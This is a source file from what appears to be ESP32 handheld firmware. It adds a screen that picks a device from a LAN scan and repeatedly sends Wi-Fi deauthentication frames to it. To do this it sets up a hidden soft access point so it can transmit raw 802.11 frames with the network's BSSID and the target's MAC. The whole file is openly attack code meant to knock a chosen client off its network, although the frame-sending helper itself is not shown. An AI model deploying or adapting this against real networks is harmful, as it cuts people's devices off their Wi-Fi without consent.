// PID::LAN_SCANNER_DEAUTH

#include "esp_wifi.h"

static uint8_t _lanScannerDeauthApBssid[6];
static uint8_t _lanScannerDeauthClientMac[6];
static int _lanScannerDeauthChannel = 1;
static String _lanScannerDeauthTargetIp;
static String _lanScannerDeauthTargetMac;
static bool _lanScannerDeauthReady = false;

static bool _lanScannerDeauthParseMac(const String& mac, uint8_t* out) {
	unsigned int value[6];
	int parsed = sscanf(mac.c_str(), "%x:%x:%x:%x:%x:%x",
		&value[0], &value[1], &value[2],
		&value[3], &value[4], &value[5]);
	if (parsed != 6) return false;

	for (int i = 0; i < 6; i++) out[i] = (uint8_t)value[i];
	return true;
}

static void _lanScannerDeauthDraw() {
	String lines[] = {
		_lanScannerDeauthTargetIp,
		_lanScannerDeauthTargetMac,
		"Deauthing...",
	};
	centeredPrintRows(lines, 3, MEDIUM_TEXT, true);
	drawSpinner();
	canvas.pushSprite(0, getStatusBarHeight());
}

void lanScannerDeauthLoop() {
	if (isSetup()) {
		_lanScannerDeauthReady = false;

		if (WiFi.status() != WL_CONNECTED) {
			centeredPrint(L->TXT_WIFI_NOT_CONNECTED, MEDIUM_TEXT);
		} else if (lanScannerSelectedIndex < 0 ||
				lanScannerSelectedIndex >= lanScannerDeviceCount) {
			centeredPrint(L->TXT_NA, MEDIUM_TEXT);
		} else {
			LanScannerDevice& device =
				lanScannerDevices[lanScannerSelectedIndex];
			const uint8_t* bssid = WiFi.BSSID();

			if (bssid == nullptr ||
					!_lanScannerDeauthParseMac(device.mac, _lanScannerDeauthClientMac)) {
				centeredPrint(L->TXT_ERROR, MEDIUM_TEXT);
			} else {
				_lanScannerDeauthTargetIp = device.ip.toString();
				_lanScannerDeauthTargetMac = device.mac;
				memcpy(_lanScannerDeauthApBssid, bssid, 6);
				_lanScannerDeauthChannel = WiFi.channel();

				// AP interface is required for esp_wifi_80211_tx. AP_STA keeps
				// the existing STA link (and its channel) alive.
				WiFi.mode(WIFI_AP_STA);
				WiFi.softAP("x", "", _lanScannerDeauthChannel, 1, 1, true);
				Wifi::deauthResetFrame();
				_lanScannerDeauthReady = true;

				Serial.printf("[lan] deauth %s (%s) via %s ch %d\n",
					_lanScannerDeauthTargetIp.c_str(),
					_lanScannerDeauthTargetMac.c_str(),
					WiFi.BSSIDstr().c_str(),
					_lanScannerDeauthChannel);
			}
		}
	}

	if (!_lanScannerDeauthReady) {
		checkExit(PID::LAN_SCANNER_SELECTED);
		return;
	}

	_lanScannerDeauthDraw();
	Wifi::deauthSendFrameToClient(
		_lanScannerDeauthApBssid,
		_lanScannerDeauthClientMac,
		_lanScannerDeauthChannel
	);

	if (checkExit(PID::LAN_SCANNER_SELECTED)) {
		WiFi.softAPdisconnect(false);
	}
}
